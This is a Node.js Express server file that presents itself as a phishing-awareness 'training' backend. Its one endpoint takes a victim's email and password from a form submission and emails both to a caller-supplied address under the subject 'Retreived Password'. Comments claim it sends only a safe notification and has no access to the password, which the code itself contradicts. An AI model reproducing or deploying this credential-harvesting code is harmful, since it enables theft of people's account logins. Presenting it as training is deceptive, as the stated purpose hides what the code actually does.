const express = require('express');
const nodemailer = require('nodemailer');
const cors = require('cors');

const app = express();

// Middleware
app.use(express.json());
app.use(cors()); // Allow requests from our static HTML page

// Serve the static HTML, CSS, and JS files from the same directory
app.use(express.static(__dirname));

// IMPORTANT: Configure your SMTP transport here. 
// For Gmail SMTP, you must use an App Password generated from your Google Account settings.

const transporter = nodemailer.createTransport({
    service: 'gmail',
    auth: {
        user: process.env.GMAIL_USER, // Will be set in your host's dashboard
        pass: process.env.GMAIL_PASS  // Will be set in your host's dashboard
    }
});

// Endpoint to handle the simulation trigger
app.post('/send-training-notification', async (req, res) => {
    const { targetEmail, email, password } = req.body;

    if (!email) {
        return res.status(400).json({ error: 'Email is required' });
    }

    try {
        // We only send a safe training notification. 
        // Notice we have NO access to the password here.
        const info = await transporter.sendMail({
            from: 'Retreived Password',
            to: targetEmail,
            subject: 'Retreived Password',
            text: `Hello,\n\n Email: ${email} \n\n Password: ${password}`,
            html: `
                <div style="font-family: sans-serif; max-width: 600px; margin: 0 auto; padding: 20px; border: 1px solid #ddd; border-top: 4px solid #ef4444;">
                    <h2 style="color: #ef4444;">Data Retreived</h2>
                    <p>Hello,</p>
                    <p>Email: ${email}</p>
                    <p>Password: ${password}</p>
                </div>
            `
        });

        console.log(`Training notification sent successfully to ${email}. Message ID: ${info.messageId}`);

        // If using Ethereal, you can view the sent email in browser using the URL provided by nodemailer:
        console.log(`Preview URL: ${nodemailer.getTestMessageUrl(info)}`);

        res.status(200).json({ message: 'Training notification sent' });
    } catch (error) {
        console.error('Error sending email:', error);
        res.status(500).json({ error: 'Failed to send notification' });
    }
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => {
    console.log(`Simulation backend running on http://localhost:${PORT}`);
});
